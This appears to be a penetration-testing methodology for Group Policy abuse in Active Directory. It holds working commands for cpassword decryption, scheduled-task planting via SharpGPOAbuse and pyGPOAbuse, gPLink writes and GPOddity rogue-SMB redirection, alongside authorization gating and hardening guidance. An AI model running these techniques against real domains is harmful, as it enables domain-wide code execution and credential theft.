---
technology: "Group Policy Objects (GPO)"
kind: bug-bounty-methodology
audience: ai-agent
family: directory-services
version: "1.1"
source: "field-mined (6 engagements) + upstream-verified primary sources; enrichment 2026-12-03 per References"
last-refresh: "2026-12-03"
provenance: "field-mined (6 engagements: Groups.xml cpassword via gpp-decrypt; cached-GPP survival + manual b64/AES script; Get-DomainGPO ACL audit + SharpGPOAbuse --AddComputerTask; GPO_manager group → --AddLocalAdmin on DC-linked GPO + gpupdate timing; New-GPO/New-GPLink creation right + --addcomputertask; GenericAll over Default Domain Policy + pyGPOAbuse) + upstream-verified: MS14-025 servicing page (cpassword removal 2014-05), PowerSploit Get-GPPPassword.ps1 (AES key bytes, null IV), SharpGPOAbuse README (full attack-type list and options), Hackndo/pyGPOAbuse repo (GitHub-verified), New-GPO/New-GPLink cmdlet usage field-observed. Thin unit — upstream-heavy per the standing doctrine; every field claim maps to a chain above. Lab-safe placeholders. Verified 2026-11-12. Supplement 2026-11-13: source: six2dez/pentest-book (post-exploitation/windows/ad/README.md, no license — rewritten with attribution), accessed 2026-11-13; adds GPO-target mapping and a cifs read variant. Enrichment 2026-12-03 (to the FastAPI standard): added where-the-money triage ranking, link-level abuse (WriteGPLink/gPLink) phase, gPCFileSysPath-redirection + NTLM-relay (GPOddity) phase, gPCMachineExtensionNames/versionNumber mechanics, VULNERABLE/SECURE config pairs, noise/scope discipline, a current-year-weighted verified CVE table, a coverage-closeout section, and a References trail. Sources consulted and verified: Microsoft Group Policy Processing docs (90-min + 0–30-min random refresh; DC 5-min refresh), Synacktiv GPOddity publication + repo (gPCFileSysPath redirection, versionNumber/gPCMachineExtensionNames updates, rogue-SMB preconditions), BloodHound WriteGPLink edge doc (link-level abuse, enforced flag, WMI/security filtering), MSRC/Rapid7 for CVE-2026-69717 and CVE-2026-50391. No prior field claim altered."
---

# GPO bug bounty methodology

Target model: EXAMPLE.COM, SYSVOL at `\\example.com\SYSVOL`, DC dc01.example.com
(198.51.100.10). Foothold: any authenticated domain user (read surface) → any
GPO write/creation right (abuse surface). Companion overview: [[gpo|GPO]].
Cross-units: rights audited via [[ad-acl]]/[[ldap-ad]]; harvested creds feed
[[ntlm]]/[[kerberos]] chains.

## Triage table

| Surface | Gate | Min privilege | Payoff |
|---|---|---|---|
| SYSVOL GPP read (cpassword) | Groups.xml/Services.xml… present | any domain user | plaintext credential |
| Cached GPP on endpoints | stale Groups.xml on hosts | local read | same, post-cleanup |
| GPO edit → task/admin (SharpGPOAbuse) | Write/GenericAll on GPO object | that ACL right | exec on linked hosts |
| GPO edit → task (pyGPOAbuse) | same, from Linux | that ACL right | same |
| GPO creation + link (New-GPO/New-GPLink) | Group-Policy-creator rights | creation right | own GPO to abuse |
| Timing | gpupdate /force or ~90-min cycle | — | delivery control |

Phase order: 0 audit GPO rights → 1 sweep SYSVOL read surface → 2 decrypt any
cpassword → 3 pick abuse (edit vs create vs link vs redirect) → 4 deliver via gpupdate.

**Authorization & volume discipline.** Everything here assumes written authorization
and rules of engagement that cover Active Directory. GPO write abuse is, by design,
code execution on every linked host — in a real domain that is a destructive,
state-changing action. Read-side work (SYSVOL sweep, ACL audit, cpassword decrypt)
is single-request and safe to do broadly; **any write (edit/create/link/redirect)
is a gated action** — scope it to one lab host or one explicitly approved target,
never a production OU or the Domain Controllers OU, unless the RoE names that target.
Decrypting a cpassword is offline math; planting a scheduled task on a DC is not a
"test." Treat the two halves of this document accordingly.

### Where the money is (triage priority)

Ranked by payoff and how often the gate is actually open, not by how clever the
technique is. The read surface pays first and cheapest; the write surface pays
biggest and costs the most risk.

| Priority | Class | GPO shape that enables it | Payoff |
|---|---|---|---|
| 1 | GPP cpassword leak | `cpassword="…"` in any SYSVOL/endpoint-cached Preferences XML | plaintext credential, offline, unauthenticated-ish (any domain user) |
| 2 | GPO edit → task/admin on a DC-linked GPO | Write/WriteDacl/GenericAll on a GPO linked to Domain Controllers OU | domain-admin-grade code execution |
| 3 | GPO edit → task/admin on a server/workstation-linked GPO | same ACL right on any linked GPO | local-admin/exec on linked hosts |
| 4 | Link-level abuse (WriteGPLink) | WriteProperty on `gPLink` of an OU/domain/site | link an attacker GPO to that scope — no GPO edit needed |
| 5 | GPO creation + link | Group-Policy-Creator-Owners / SeMachineAccount + link right | mint and link your own GPO |
| 6 | gPCFileSysPath redirection (GPOddity) | Write on the GPC when SYSVOL GPT write is denied (e.g. relayed/machine ctx) | serve a rogue GPT from your host; stealthier, no SYSVOL write |
| 7 | Delegation design flaw | over-broad "GPO manager" group, Authenticated Users on a GPO | the delegation IS the finding |
| 8 | Cached GPP on endpoints | stale `Groups.xml` under `…\Group Policy\History\` on a host | same credential, survives GPO deletion |

Priorities 2–6 are write/state-changing — gate them (see above). Priority 1, 7, 8
are read/audit findings you can demonstrate without touching a single policy.

## Phase 0 — Audit rights first (cheap, from LDAP)

```powershell
Get-DomainGPO | select displayName, gpcfilesyspath            # observed in the field
Get-DomainGPO | Get-ObjectAcl | ? { $_.ActiveDirectoryRights -match 'WriteProperty|WriteDacl|GenericAll' }
# BloodHound view: GPO nodes → "GPO File Path" field ends in the {GUID} (observed)
```

What counts: WriteProperty/GenericAll/WriteDacl on a GPO object; membership in
groups delegated "full control" of specific GPOs (one observed case: a
GPO_manager group over SecurityUpdates, linked to DC-01); Group-Policy-creator rights
on the domain (→ Phase 4, creation path). Which OUs/domains the GPO links to
(gPLink) decides the blast radius — a GPO linked to the Domain Controllers OU
is domain-admin-grade.

Also audit the **container** side, not just the GPO object: `WriteProperty` on the
`gPLink` attribute of an OU, the domain head, or a site is the Priority-4 link-level
path (Phase 4.5) — it lets you attach a GPO without ever editing one. From BloodHound,
these are the `WriteGPLink`, `GenericWrite`, `WriteDacl`, and `WriteOwner` edges
pointing at OU/Domain/Site nodes.

```powershell
# Linux equivalents for the same audit (from a non-domain host)
# bloodhound-python -c ACL -u user -p 'pw' -d example.com -dc dc01.example.com
# then query GpLink / GenericAll edges in the BloodHound UI
```

**Decision point after Phase 0.** You now hold one of four write positions, each a
different phase: (a) edit right on a GPO → Phase 3; (b) creation right → Phase 4;
(c) gPLink write on a container → Phase 4.5; (d) GPC write but *no* SYSVOL write
(relay/machine context, ACL mismatch) → Phase 4.6. If you hold none, you are a
read-only operator — stay in Phases 1–2 and report the delegation itself if it is
over-broad (Priority 7). **Evidence to capture:** the exact ACE (trustee SID →
right → GPO/OU DN), the GPO's `gPCFileSysPath` (the `{GUID}`), and its `gPLink`
targets. One screenshot of the BloodHound path from your principal to a DC-linked
GPO is the single most convincing artifact for this class.

## Phase 1 — SYSVOL read sweep

```bash
smbclient //198.51.100.10/SYSVOL -U 'EXAMPLE\user' -N 2>/dev/null || \
smbclient //198.51.100.10/SYSVOL -U 'user@example.com'
#   recursively fetch Policies/*/MACHINE|USER/Preferences/**/*.xml
grep -rEi 'cpassword="' Policies/            # hit = Phase 2
# preference files worth the grep: Groups.xml Services.xml ScheduledTasks.xml
#   Drives.xml DataSources.xml Printers.xml
```

Also check endpoint caches (`C:\ProgramData\Microsoft\Group Policy\History\…`
on any host you touch) — Groups.xml outlives GPO deletion there; only
unlinking clears it (field-verified mitigation note).

Expected output when the surface is live: `grep` returns a line like
`<Properties ... cpassword="j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw" .../>`
inside `Groups.xml` (or Services/ScheduledTasks/Drives/DataSources/Printers XML).
A clean modern domain returns nothing — that is a *negative* result, not a failed
sweep; note it (see Coverage closeout). **Evidence to capture:** the full XML
element (so the triager can confirm it was a real stored credential, not a blank),
the UNC path it came from, and whether it was live SYSVOL or an endpoint cache
(the cache finding proves the mitigation gap — the GPO was "fixed" but the host
still holds the secret). Do not fetch the whole SYSVOL tree if the program frowns
on bulk reads; target the six preference filenames by name.

## Phase 2 — Decrypt cpassword

```bash
gpp-decrypt <cpassword-value>          # observed: service-account cred → domain win
```

Or by hand (one engagement rolled its own): the value is base64; decrypt
AES-256-CBC with the Microsoft-published key (verified from PowerSploit's
Get-GPPPassword.ps1):

```python
from base64 import b64decode
from Crypto.Cipher import AES
key = bytes([0x4e,0x99,0x06,0xe8,0xfc,0xb6,0x6c,0xc9,0xfa,0xf4,0x93,0x10,0x62,0x0f,0xfe,0xe8,
             0xf4,0x96,0xe8,0x06,0xcc,0x05,0x79,0x90,0x20,0x9b,0x09,0xa4,0x33,0xb6,0x6c,0x1b])
#   = 4e9906e8fcb66cc9faf49310620ffee8f496e806cc057990209b09a433b66c1b
pw  = b64decode(cpassword + "=" * ((4 - len(cpassword) % 4) % 4))
print(AES.new(key, AES.MODE_CBC, b"\x00"*16).decrypt(pw).rstrip(b"\x00"))
# empty cpassword = user set a password with the field blank (no cred); MS14-025-era
# domains should return no NEW cpassword — a live one is a hygiene time machine.
```

The key is the one Microsoft published in the MSDN GPP documentation and that
PowerSploit's Get-GPPPassword.ps1 hardcodes — it is a factual constant, identical
in every domain, which is exactly why `cpassword` is plaintext-equivalent. Decryption
is deterministic offline work: no requests to the target, no risk, infinite retries.

**Decision point.** The XML around the `cpassword` names the account (`userName=` /
`accountName=` / `runAs=`) and often the context (a `Groups.xml` setting the local
Administrator password; a `Services.xml` service account; a `ScheduledTasks.xml`
run-as). Map the recovered credential before you use it: a local-admin password
pushed to every workstation is lateral movement across the estate; a service account
may be Kerberoastable-adjacent or already privileged. **Evidence to capture:** the
ciphertext, the recovered plaintext (redact in the report body — prove you decrypted
it, do not paste a live domain credential in full), the account name, and the scope
the GPP pushed it to. Validating the credential (a single `ldap`/`smb` auth, not a
spray) is the proof it is live — keep it to one bind.

## Phase 3 — GPO edit abuse (rights held)

```powershell
# C# side (README-verified attack types; all three forms observed in the field)
SharpGPOAbuse.exe --AddLocalAdmin    --UserAccount user.bob --GPOName "SecurityUpdates"   # observed
SharpGPOAbuse.exe --AddComputerTask  --GPOName "privesc" \   # observed
    --Author EXAMPLE\\user.bob --TaskName "t" --Command "powershell -enc <b64>"
# other README options: --AddUserTask --AddUserScript --AddComputerScript --AddUserRights
#   (--AddUserRights "SeTakeOwnershipPrivilege,…" style — one field case used --AddComputerTask)
```

```bash
# Python side, from Linux (observed — GenericAll over Default Domain Policy)
python3 pygpoabuse.py example.com/gpoadm:'Password123!' \
  -command "powershell -exec bypass -enc <b64payload>" \
  -dc-ip 198.51.100.10 -gpo-id 31B2F340-016D-11D2-945F-00C04FB984F9
```

SharpGPOAbuse writes an *immediate scheduled task* (or rights/admin entry) into
the GPT and updates the gPCFileSysPath-side files; pyGPOAbuse does the same via
SMB to SYSVOL — both leave the task dormant until policy refresh.

**Preconditions:** a confirmed Phase-0 edit right (Write/WriteProperty/WriteDacl/
GenericAll) on the specific GPO, write access to its SYSVOL GPT, and knowledge of
its `{GUID}` (`-gpo-id` / `--GPOName`). **Expected output:** SharpGPOAbuse prints
`[+] The GPO was modified ...` / `Wait for the GPO refresh cycle`; pyGPOAbuse prints
the task it wrote and the GUID. Neither executes anything yet — the task is on disk,
waiting for Phase 5.

**Why a correct edit sometimes still doesn't fire — the CSE gate.** A client only
runs a given policy section if the GPO's `gPCMachineExtensionNames` (computer half)
or `gPCUserExtensionNames` (user half) attribute lists the GUID of the client-side
extension that handles it, *and* the `versionNumber` attribute has incremented so the
client decides the GPO changed. SharpGPOAbuse/pyGPOAbuse/GPOddity set both for you —
the Scheduled-Tasks CSE GUID (`{AADCED64-746C-4633-A97C-D61349046527}`) plus the
Preferences tool-extension GUID (`{CAB54552-DEEA-4691-817E-ED4A4D1AFC72}`), and bump
`versionNumber`. If you hand-edit SYSVOL XML without
touching these attributes, nothing runs: the client never re-reads the GPO and never
loads the CSE. When a planted task does not deliver, check these two attributes before
blaming timing. (Defence mirror: Elastic's "Scheduled Task Execution at Scale via GPO"
rule alerts on exactly this attribute pair appearing together, or on a write to
`ScheduledTasks.xml` under SYSVOL — assume the edit is detectable.) **Evidence to capture:** the task-definition XML written into the GPT,
the before/after `versionNumber`, and the GPO DN — enough to prove the modification
without needing it to have executed on a live host (you usually do *not* want it to
execute on anything but an approved lab box).

## Phase 4 — GPO creation abuse (creation rights held)

```powershell
New-GPO -Name privesc | New-GPLink -Target "OU=EXAMPLE,DC=example,DC=com"   # observed
# then treat your own GPO exactly like Phase 3 (--gponame "privesc")
```

Creation beats edit when no existing GPO is writable — you mint the object,
link it where you have link rights, and abuse it. Note New-GPLink needs rights
on the target OU/site as well.

## Phase 4.5 — Link-level abuse: writing gPLink (no GPO edit needed)

When you cannot edit any GPO but you *can* write the `gPLink` attribute of an OU,
the domain head, or a site (BloodHound `WriteGPLink`, or a `GenericAll`/`WriteDacl`/
`WriteOwner` edge on the container that you convert to it), you link a GPO you *do*
control to that scope. Every computer and user under the container — including nested
OUs — then processes your policy. This is Priority 4: the container's ACL is the
vulnerability, not any GPO's.

```powershell
# Windows side: create (Phase 4) or reuse a GPO you control, then link it
New-GPO -Name "update-policy" | New-GPLink -Target "OU=Workstations,DC=example,DC=com"
# From PowerView, the raw gPLink write (no GroupPolicy module needed):
Set-DomainObject -Identity "OU=Workstations,DC=example,DC=com" `
  -Set @{'gPLink'='[LDAP://cn={GUID},cn=policies,cn=system,DC=example,DC=com;0]'}
```

```bash
# Linux side: pyGPOAbuse against your linked GPO, or GPOddity's link workflow
python3 pygpoabuse.py example.com/user:'pw' -gpo-id <GUID> \
  -command "powershell -enc <b64>" -dc-ip 198.51.100.10
```

Two levers from the BloodHound edge doc worth knowing. **Enforced link:** a gPLink
value with the enforced bit set (`;2` suffix instead of `;0`) bypasses *Block
Inheritance* set lower in the tree — use it when a target OU blocks inherited GPOs.
**Scoping:** WMI filters or security filtering on the GPO limit which principals it
hits — a defender uses this to narrow blast radius; an attacker can use it to *scope
the payload to one approved test account* and keep the demonstration contained. A
site link reaches that site's domain controllers and any host whose subnet maps to
the site (the Default-First-Site-Name catches unmapped hosts) — a quiet path to DCs
that is not the Domain Controllers OU.

**Decision point / scope discipline:** linking to the domain head or
Default-First-Site-Name is maximal blast radius and almost never appropriate on a
live engagement — prefer a narrow OU you were told to target, and use security
filtering to bind the GPO to one test principal. **Evidence to capture:** the
before/after `gPLink` value on the container, the GPO DN you linked, and the
computed scope (which hosts would process it) — the scope *is* the impact.

## Phase 4.6 — gPCFileSysPath redirection (GPOddity, for relay/machine context)

The classic edit path (Phase 3) needs write access to the GPT files under SYSVOL.
In two common situations you have **GPC write (LDAP) but not GPT write (SMB)** — most
often a relayed user whose GPO write right is applied over LDAP while the SYSVOL ACL
is unchanged (pyGPOAbuse-style SYSVOL writes return `STATUS_ACCESS_DENIED`). The
`gPCFileSysPath` attribute tells clients *where* to fetch the GPT, and the server
does not validate that it points at SYSVOL. Redirect it to an attacker-hosted SMB
share serving a cloned-and-weaponized GPT. This is Synacktiv's GPOddity.

```bash
# verified flag shapes from the GPOddity repo/publication (placeholders substituted)
python3 gpoddity.py --gpo-id '<GUID>' --domain 'example.com' \
  --username 'ATTACKER$' --password '<machine-acct-pw>' \
  --command 'net user ... /add && net localgroup administrators ... /add' \
  --rogue-smbserver-ip ATTACKER_IP --rogue-smbserver-share 'share'
# the tool: clones the GPT → injects ScheduledTasks.xml → over LDAP bumps
#   versionNumber and updates gPCMachineExtensionNames → sets gPCFileSysPath to the
#   rogue share → serves it and waits → on CTRL+C / --just-clean restores all three
#   attributes (gPCFileSysPath, versionNumber, gPCMachineExtensionNames)
```

Preconditions and constraints, all from the GPOddity publication:
- **Write on the GPC** (example rights: `WriteDACL` or `GenericWrite`); in the relay
  scenario, an `ntlmrelayx` LDAPS target plus `write_gpo_dacl user <gpoSID>` to self-grant.
- A **machine account** (any domain user may create up to 10 by default); the rogue
  SMB server must present that machine account's name as its DNS/NetBIOS name
  (a CVE-2015-005-era check) and negotiate the NETLOGON secure channel at
  `RPC_C_AUTHN_LEVEL_PKT_PRIVACY` or the DC rejects it (event 5827).
- The rogue share **must not** be named `SYSVOL` or `NETLOGON` — UNC path hardening
  demands mutual auth on those names and the rogue server fails.
- It still works with SMB signing on: the client validates `FSCTL_VALIDATE_NEGOTIATE_INFO`,
  which is why the tool uses the NETLOGON session key rather than forging an unsigned server.

Why reach for it over Phase 3: **stealth and safety.** GPOddity never writes the live
GPT (so it cannot corrupt the real GPO the way in-place SYSVOL edits can) and restores
every attribute on cleanup, leaving no dormant task in the policy. A related 2025
public technique hijacks GPO UNC paths directly for the same effect. **Evidence to
capture:** the before/after `gPCFileSysPath`, the relay/ACL precondition that forced
the redirect (prove GPT write was denied), and the restored state after cleanup.
This is a **heavily state-changing, relay-dependent** chain — explicitly authorized,
contained targets only; never run the rogue server against production clients at large.

## Phase 5 — Delivery (the timing game)

```powershell
gpupdate /force      # on any linked host you can reach (as the right user/machine)
# default background refresh (verified, Microsoft Group Policy Processing docs):
#   member computers/users ~90 min + a randomized offset of 0–30 min
#   DOMAIN CONTROLLERS refresh every 5 min — a DC-linked GPO applies fast on its own
# machine-half tasks (--AddComputerTask / MACHINE-side writes) apply at machine refresh
# user-half tasks wait for the target user's session
```

The 5-minute DC refresh is the quiet accelerator: a GPO linked to the Domain
Controllers OU (or a site containing DCs) does not need a `gpupdate` you trigger —
it lands within five minutes on its own. That is also why the DC-linked edit is
Priority 2: fastest delivery and highest privilege in one.

Decision points: linked-to-DCs GPO → the 5-minute cycle delivers domain-grade
effect without you touching a host; a host you already control → `gpupdate /force`
locally is instant and leaves the smallest footprint; EDR watches `gpupdate` →
wait a cycle instead. **Cleanup (gated action, do it):** SharpGPOAbuse/pyGPOAbuse
edits are file changes in SYSVOL plus `versionNumber`/`gPCMachineExtensionNames`
attribute bumps — revert the attributes and delete the added task files when the
PoC is captured; GPOddity's `--just-clean` restores its three attributes for you.
**Evidence to capture:** that the task executed on an *approved* host (a benign
marker — a file write, a short-lived local account you then remove — never a
destructive command), the timestamp vs. the refresh window, and confirmation that
cleanup restored the GPO. Prefer proving delivery on one lab host over demonstrating
it domain-wide.

## Code/config pairs — the GPO failure modes

GPO's "code-level" failure modes are configuration and ACL design, not application
source. The vulnerable and secure shapes below are what you are actually diffing on
an engagement.

### GPP stored credential vs. LAPS

```xml
<!-- VULNERABLE — Groups.xml pushing a fixed local-admin password to every host -->
<Groups ...>
  <User name="Administrator (built-in)" ...>
    <Properties action="U" newName="" fullName="" userName="Administrator"
      cpassword="j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw"/>   <!-- plaintext-equivalent -->
  </User>
</Groups>
```

```text
SECURE — no password in policy at all. Local admin passwords are randomized and
escrowed per-host by LAPS/Windows LAPS; the GPP "set password" action is never used.
Post-MS14-025 the GUI cannot even store a new cpassword — a live one is legacy residue.
```

### Delegated GPO ACL

```text
VULNERABLE — a broad principal can edit a GPO:
  Trustee: AUTHENTICATED USERS (or "All Staff", or a stale "GPO_manager" group)
  Right:   WriteProperty / GenericAll  on  CN={GUID},CN=Policies,...
  Linked:  Domain Controllers OU
  => every member can plant an immediate task that runs as SYSTEM on every DC.

SECURE — only a dedicated, tiered admin group (Protected Users, no NTLM) edits GPOs;
  Authenticated Users hold Read only; no human-sized group holds Write/GenericAll on
  a GPO linked to Tier-0 containers. Delegation is per-GPO and reviewed.
```

### gPLink delegation on a container

```text
VULNERABLE — WriteProperty on the gPLink attribute of a broad OU (or the domain head)
  granted to a non-admin group => that group links any GPO it controls to the scope,
  no GPO edit required (Phase 4.5).

SECURE — gPLink write is held only by GPO admins; OU delegation grants object-type-
  scoped rights (e.g. reset password on user objects) and explicitly NOT the container's
  gPLink / WriteDacl / WriteOwner.
```

### gPCFileSysPath trust

```text
VULNERABLE (by design, not patchable) — clients fetch the GPT from whatever
  gPCFileSysPath says; a GPC writer can point it off-SYSVOL (Phase 4.6 / GPOddity).
SECURE (compensating) — tight GPC write ACLs; Protected Users for GPO admins (blocks
  the NTLM relay that bootstraps the write); LDAP signing + channel binding enforced
  so the relay that grants GPC write fails before it starts.
```

## Noise & scope discipline — what NOT to do at volume

- **Do not bulk-pull all of SYSVOL** on programs that watch for mass reads. Target the
  six preference filenames; a recursive `smbclient` of the whole share is loud and
  rarely buys more than the named grep.
- **Do not spray a recovered cpassword.** One authentication validates it is live;
  a credential-stuffing sweep across the estate is a different, usually-out-of-scope test.
- **Never plant a task on a production OU, the domain head, or the Domain Controllers
  OU to "see if it works."** That is code execution on real hosts. Prove the write on
  one approved lab target; the ACL finding stands on its own without domain-wide delivery.
- **Do not run the GPOddity rogue SMB server where arbitrary production clients can
  reach it** — scope the GPO (security filtering) and the network so only an approved
  test host processes the rogue GPT.
- **Keep gpupdate-triggered execution benign and reversible** — a marker file or a
  short-lived account you remove, never a destructive or persistence-grade payload,
  and never left behind.
- **No volume anywhere the RoE doesn't cover it.** Read/audit/decrypt is low-volume by
  nature; every write is single-target and gated. One clean PoC beats ten noisy ones.

## Verified CVE quick table (current-year weighted)

GPO abuse is overwhelmingly a *design/ACL* bug class — the cpassword, edit, link, and
redirect techniques above are not CVEs, they are features used against the domain. The
rows below are the live-technique or current-year advisories worth a direct check; the
pre-2025 entries get one line of context only.

| ID / technique | Component | What it is | Status / fix |
|---|---|---|---|
| GPP `cpassword` | Group Policy Preferences | Published AES key makes stored passwords plaintext; **storage** removed by MS14-025 (May 2014), cached copies survive | mitigated 2014; residue + endpoint caches still live — Priority 1 |
| GPOddity (technique) | gPCFileSysPath redirection + NTLM relay | GPC writer redirects GPT fetch to a rogue SMB share; no SYSVOL write needed | design behavior, not patched — compensate with LDAP signing/channel binding, Protected Users |
| WriteGPLink (technique) | gPLink on OU/domain/site | Link an attacker GPO to a scope without editing a GPO | design behavior — tighten container ACLs |
| CVE-2026-69717 | Windows Group Policy | Untrusted-pointer-dereference elevation of privilege, network vector, authorized attacker | Important, CVSS 8.0; fixed Sep 2026 Patch Tuesday |
| CVE-2026-50391 | Windows Group Policy | Group Policy elevation-of-privilege | CVSS 7.8; fixed Jul 2026 Patch Tuesday |

The two 2026 CVEs are *client-side* GPSVC elevation bugs (a patched host is not
exploitable) — distinct from the design-level abuse that is the core of this page and
that no patch closes. Check them when you can fingerprint an unpatched client in an
authorized host assessment; they are not the bounty surface the rest of this document
is about. Audit the *deployed* patch level, not an assumed one.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove* and could not. For each, record the
method, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A SYSVOL/endpoint file hands over a credential | no `cpassword` (or other stored secret) in any Preferences XML, live or cached (Phases 1–2) |
| A non-Tier-0 principal can edit a GPO | every GPO's write ACL is held only by dedicated admins; no human-sized/legacy group has Write/GenericAll (Phase 0) |
| A principal can link a GPO to a sensitive scope | no non-admin holds gPLink/WriteDacl/WriteOwner on an OU, the domain, or a DC-bearing site (Phase 0, 4.5) |
| A GPO write survives without SYSVOL write | GPC-only writers cannot redirect gPCFileSysPath because the write ACL/relay precondition does not exist (Phase 4.6) |
| A delegation is over-broad | every "GPO manager" / delegated group is scoped and tiered, not a catch-all over Tier-0 GPOs (Priority 7) |
| A planted change would actually deliver | gPCMachineExtensionNames/versionNumber and CSE gating mean a hand-edit would be inert; tooling-grade edits are the real test (Phase 3) |

The claim you can rarely close from outside the domain: whether an endpoint still holds
a **cached** `Groups.xml` after the GPO was "remediated." Name it as a per-host hunt
(unlink, not delete, clears it) rather than asserting the estate is clean from a SYSVOL
read alone.

## Tool map (prose)

gpp-decrypt and the Get-GPPPassword PowerSploit script (cpassword), SharpGPOAbuse
(C#, edit abuse), pyGPOAbuse (Python, edit abuse from Linux — Hackndo), PowerView
Get-DomainGPO/Get-ObjectAcl and BloodHound (rights audit), GroupPolicy module
New-GPO/New-GPLink (creation abuse), smbclient/smbmap (SYSVOL sweep — [[smb]]),
gpupdate (delivery). The ACL side of every write is [[ad-acl]]; the reads ride
[[ldap-ad]]. For the newer paths: PowerView Set-DomainObject or New-GPLink for
link-level abuse (gPLink write — Phase 4.5), GPOddity (Synacktiv, Python, built on
pyGPOAbuse) for gPCFileSysPath redirection in relay/machine context (Phase 4.6,
pairs with ntlmrelayx and Powermad/machine-account creation), and BloodHound's
WriteGPLink/GenericAll/WriteDacl/WriteOwner edges to find the container ACLs those
two phases need.

## Supplement (2026-11-13) — small deltas from six2dez/pentest-book

Rewritten from six2dez/pentest-book (`post-exploitation/windows/ad/README.md`, no license — rewritten with attribution), accessed 2026-11-13. Diff-first: nearly everything in the source's GPP material (SYSVOL sweep, cpassword decrypt, edit/create abuse, delivery timing) is already the core of this page — two small deltas earned their place.

**S1. Map targets TO GPOs before choosing one.** The Phase 0 audit walks GPO → rights; the inverse walk picks the victim: PowerView's `Find-GPOComputerAdmin -ComputerName <host>` and `Get-DomainGPO -ComputerName <host>` name exactly which GPOs apply to a host you already control — a writable GPO found that way converts to execution on YOUR box immediately (no waiting on a DC refresh), and `Get-NetGPOGroup` narrows to GPOs that push local-group membership (the --AddLocalAdmin shape of Phase 3).

**S2. SYSVOL read sweep without smbclient.** On a Linux foothold that lacks smbclient, mount the share over CIFS and grep locally: `mount.cifs -o domain=example.com,username=user //198.51.100.10/SYSVOL /mnt` then `grep -ir 'password' /mnt` — the same sweep as Phase 1 with different plumbing (Windows-side equivalent: `findstr /s /n /i /p password \\example.com\SYSVOL\example.com\*`).

## References

Primary and upstream sources consulted for this methodology, grouped by the claim they ground. Techniques are the product; CVE rows are a deliberately thin, current-year-weighted check.

- Microsoft, *Group Policy Processing* (refresh cadence: ~90 min + 0–30 min randomized offset for member computers/users; domain controllers every 5 min) — https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-processing
- Microsoft, *Periodic Refresh Processing* / *Background Refresh of Group Policy* (randomization and background-refresh behavior) — https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-2000-server/cc978270(v=technet.10)
- MS14-025 servicing guidance — GPP `cpassword` storage removal (May 2014); cached copies on endpoints are the residual surface (field-verified) — Microsoft Security Bulletin MS14-025.
- PowerSploit `Get-GPPPassword.ps1` — the published AES-256-CBC key bytes and null IV used by GPP `cpassword` (factual constant) — https://github.com/PowerShellMafia/PowerSploit
- FSecureLABS *SharpGPOAbuse* — attack types (`--AddLocalAdmin`, `--AddComputerTask`, `--AddUserTask`, `--AddUserScript`, `--AddComputerScript`, `--AddUserRights`), `--GPOName`, and the immediate-task CSE behavior — https://github.com/FSecureLABS/SharpGPOAbuse
- Hackndo *pyGPOAbuse* — Linux edit-abuse port; `-gpo-id`, `-command`, `-dc-ip` — https://github.com/Hackndo/pyGPOAbuse
- Synacktiv, *GPOddity: exploiting Active Directory GPOs through NTLM relaying, and more* — gPCFileSysPath redirection, `versionNumber`/`gPCMachineExtensionNames` updates, rogue-SMB preconditions (non-SYSVOL/NETLOGON share name, NETLOGON secure channel at `RPC_C_AUTHN_LEVEL_PKT_PRIVACY`, machine-account DNS/NetBIOS naming), `--just-clean` cleanup — https://synacktiv.com/en/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more
- Synacktiv *GPOddity* repository (verified flag shapes: `--gpo-id`, `--rogue-smbserver-ip`, `--rogue-smbserver-share`, `--gpo-type`, `--no-smb-server`, `--just-clean`) — https://github.com/synacktiv/GPOddity
- BloodHound (SpecterOps) *WriteGPLink* edge documentation — link-level abuse of `gPLink` on OU/Domain/Site, the enforced-link bypass of Block Inheritance, and WMI/security filtering to scope impact — https://bloodhound.specterops.io/resources/edges/write-gp-link
- Elastic Security, *Scheduled Task Execution at Scale via GPO* detection rule — confirms the two CSE GUIDs (`AADCED64-746C-4633-A97C-D61349046527` Scheduled Tasks, `CAB54552-DEEA-4691-817E-ED4A4D1AFC72` Preferences) written to gPCMachineExtensionNames, and the `ScheduledTasks.xml` SYSVOL write — https://www.elastic.co/guide/en/security/current/scheduled-task-execution-at-scale-via-gpo.html
- Microsoft MSRC, *CVE-2026-69717 — Windows Group Policy Elevation of Privilege Vulnerability* (untrusted pointer dereference, network, CVSS 8.0, Sep 2026) — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-69717
- Rapid7, *Patch Tuesday July 2026* — CVE-2026-50391, Windows Group Policy elevation of privilege (CVSS 7.8) — https://www.rapid7.com/blog/post/em-patch-tuesday-july-2026/
- six2dez/pentest-book, `post-exploitation/windows/ad/README.md` (no license — rewritten with attribution; grounds the 2026-11-13 supplement's target-mapping and CIFS-mount variants) — https://github.com/six2dez/pentest-book
